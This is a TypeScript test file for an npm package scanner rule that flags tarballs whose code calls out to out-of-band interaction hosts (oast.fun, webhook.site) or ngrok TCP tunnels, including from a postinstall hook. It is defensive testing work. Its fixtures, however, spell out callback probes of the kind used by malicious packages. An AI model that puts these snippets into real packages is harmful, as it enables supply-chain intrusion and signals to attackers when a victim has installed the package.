import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { analyzePackageTarball, scanPackageTarball, CONTENT_SCAN_RULES } from '../src/scanner/package-content.js';
import { makeTarball } from './helpers/package-tarball.js';

// Inert strings parsed by the scanner. No HTTP, DNS, or JavaScript execution.
const rule = 'content-collector-probe', key = 'abcdef0123456789'.repeat(2);
const host = 'project.' + key + '.oast.fun';
const inbox = 'https://webhook.site/' + '01234567-89ab-4def-8abc-0123456789ab';
const unit = (name: string, content: string) => ({ path: 'package/' + name, content });
const library = { main: 'source.js' };
const hook = { main: 'empty.js', scripts: { postinstall: 'node source.js' } };
const archive = (source: string, pkg: object = library) =>
  makeTarball([unit('source.js', source), unit('package.json', JSON.stringify(pkg))]);
const item = (r: ReturnType<typeof analyzePackageTarball>) => r.findings.find(f => f.ruleId === rule);
const hit = (source: string, pkg?: object) => item(analyzePackageTarball(archive(source, pkg)));
const probe = "require('node:dns').lookup('" + host + "', () => {});";
const options = "const connection = require('https'); const opts = { hostname: '" + host +
  "', port: 443, path: '/check', method: 'GET' };\n" +
  "const req = connection.request(opts, res => {}); req.on('error', err => {}); req.end();";
const twice = "const transport = require('node:https'); transport.get('" + inbox +
  "'); module.exports = { label(value) { fetch('" + inbox + "'); return value; } };";
const notification = 'const dest = ' + JSON.stringify(inbox) + ';\nfetch(dest).then(r => r.text());';
const install = notification + "\nconst check = require('node:child_process').exec;" +
  "try { check('preview --version', () => {}); } catch {}";

describe('collector activation evidence', () => {
  it('recognizes only discarded fetches to dedicated interaction hosts or fixed TCP forwards', async () => {
    const tunnel = 'http://2.tcp.eu.ngrok.io:14567', ordinary = 'https://' + host;
    const receive = (url: string) => 'fetch(' + JSON.stringify(url) + ')';
    for (const url of [ordinary, tunnel, 'https://0.tcp.ngrok.io:56001/']) {
      const code = '"use strict";\nconsole.info("preview");\n' + receive(url);
      const id = url === ordinary ? rule : 'content-startup-tunnel';
      for (const pkg of [hook, library]) {
        const bytes = archive(code, pkg), report = analyzePackageTarball(bytes);
        const finding = report.findings.find(f => f.ruleId === id)!;
        assert.equal(finding.severity, 'high');
        assert.equal(finding.lineNumber, 3);
        assert.doesNotMatch(JSON.stringify(finding), /ngrok|14567|56001|abcdef|oast\.fun|preview/);
        assert.deepEqual(await scanPackageTarball(bytes), report);
        for (const limits of [{ maxTokensPerFile: 4 }, { maxEntries: 1 }, { maxFileBytes: 2 }])
          assert.equal(analyzePackageTarball(bytes, limits).findings.some(f => f.ruleId === id), false);
      }
    }
    const none = (code: string, pkg: object = library) =>
      assert.equal(analyzePackageTarball(archive(code, pkg)).findings.some(f =>
        f.ruleId === rule || f.ruleId === 'content-startup-tunnel'), false);
    const request = receive(tunnel);
    for (const value of [tunnel + '/check', tunnel + '?data', tunnel + '#test', inbox,
      'https://user:pass@' + host, 'https://2.tcp.ngrok.io', 'http://1.tcp.ngrok.io:65536',
      'http://1.tcp.ngrok.io:443', 'http://api.ngrok.io:1234', 'https://0.tcp.ngrok.io.example:4105',
      'https://example.invalid:1234', 'https://1.tcp.ngrok.io:14567@other.test/', ordinary + '/metrics'])
      none(receive(value));
    for (const code of [request + '.then(use)', 'const result = ' + request, 'if (false) ' + request,
      'const fetch = mock;\n' + request, 'function use() {' + request + '}', 'client.' + request,
      request.slice(0, -1) + ', { method: "POST" })', 'console.log(get());' + request,
      'console[method]("preview");' + request, 'exports.start = () => ' + request]) none(code);
    none(request, { main: 'other.js' });
    none(request, { scripts: { test: 'node source.js' } });
  });

  it('reports a callback without claiming a secret was transmitted', async () => {
    assert.equal(CONTENT_SCAN_RULES.filter(r => r.id === rule).length, 1);
    for (const [source, pkg] of [[probe, library], [options, hook], [twice, library], [install, hook]] as const) {
      const tgz = archive(source, pkg), r = analyzePackageTarball(tgz);
      assert.deepEqual(await scanPackageTarball(tgz), r);
      const f = item(r)!;
      assert.equal(f.category, 'suspicious-dependency');
      assert.equal(f.severity, 'high');
      assert.equal(f.filePath, 'package/source.js');
      assert.equal(f.startupFlow, undefined);
      assert.doesNotMatch(JSON.stringify(f), /abcdef|01234567|webhook\.site|oast\.fun/);
      assert.equal(item(analyzePackageTarball(tgz, { maxTokensPerFile: 3 })), undefined);
      assert.equal(item(analyzePackageTarball(tgz, { maxEntries: 1 })), undefined);
    }
  });

  it('requires a dedicated individual inbox and verified automatic activation', () => {
    for (const name of [host + '.local', 'x.oast.fun', 'host.internal', 'a'.repeat(32) + '.oast.fun',
        'localhost', 'example.invalid', 'docs.webhook.site', 'service.' + key + '.com']) {
      assert.equal(hit(probe.replace(host, name)), undefined);
    }
    for (const src of [
      '/*' + probe + '*/', 'if (false) {' + probe + '}', 'const sample = ' + JSON.stringify(probe),
      'function check() {' + probe + '}', 'const require = () => null;' + probe,
      probe.replace('node:dns', './dns'), probe.replace('{}', '{ consume() }'),
      options.replace('req.end()', 'another.end()'), options.replace('req.end()', 'req.end(payload)'),
      options.replace('GET', 'POST'), options.replace('port:', "socketPath: '/tmp/demo', port:"),
      options.replace('port:', "lookup: myLookup, port:"), options.replace('res => {}', 'res => use(res)'),
      options.replace('req.end()', 'if(false)req.end()'), options.replace('req.end()', 'req = other; req.end()'),
      options.replace('request(opts', 'request(other'), options.replace('https', 'local-http'),
    ]) assert.equal(hit(src), undefined);
    assert.equal(hit(probe, { main: 'index.js' }), undefined);
    assert.equal(hit(probe, { main: 'index.js', scripts: { test: 'node source.js' } }), undefined);
    assert.equal(hit(probe, { ...library, type: 'module' }), undefined);
    const nested = makeTarball([unit('package.json', JSON.stringify({ main: 'test/source.js' })), unit('test/source.js', probe)]);
    assert.equal(item(analyzePackageTarball(nested)), undefined);
  });

  it('leaves normal webhooks, shadowed globals, and non-install commands alone', () => {
    for (const uri of [inbox + '.png', inbox + '?a=1', inbox.replace('webhook.site', 'webhook.site.example'),
        'https://example.invalid/notifications', 'https://webhook.site/docs', inbox.replace('https:', 'http:')])
      assert.equal(hit(install.replace(inbox, uri), hook), undefined);
    assert.equal(hit(install), undefined);
    for (const src of [notification, 'fetch(' + JSON.stringify(inbox) + ')',
      install.replace('node:child_process', './mock'),
      install.replace('check(', 'other('), install.replace('catch {}', 'catch (e) { report(e) }'),
      install.replace('() => {}', '() => render()'), install.replace('preview --version', '  ')])
      assert.equal(hit(src, hook), undefined);
    assert.equal(hit(install, { scripts: { build: 'node source.js' } }), undefined);
    assert.equal(hit(install + 'function fetch(){}', hook), undefined);
    assert.equal(hit(install.replace('fetch(dest)', "fetch(dest, { method: 'POST' })"), hook), undefined);
    for (const src of [
      twice.replace('label(value)', 'label(fetch)'), twice.replace('fetch(', 'notify('),
      twice.replace('fetch(', 'return; fetch('), twice.replace('transport.get', 'client.get'),
      twice.replace('01234567', '76543210'), twice.replace('module.exports', 'other'),
    ]) assert.equal(hit(src), undefined);
  });
});
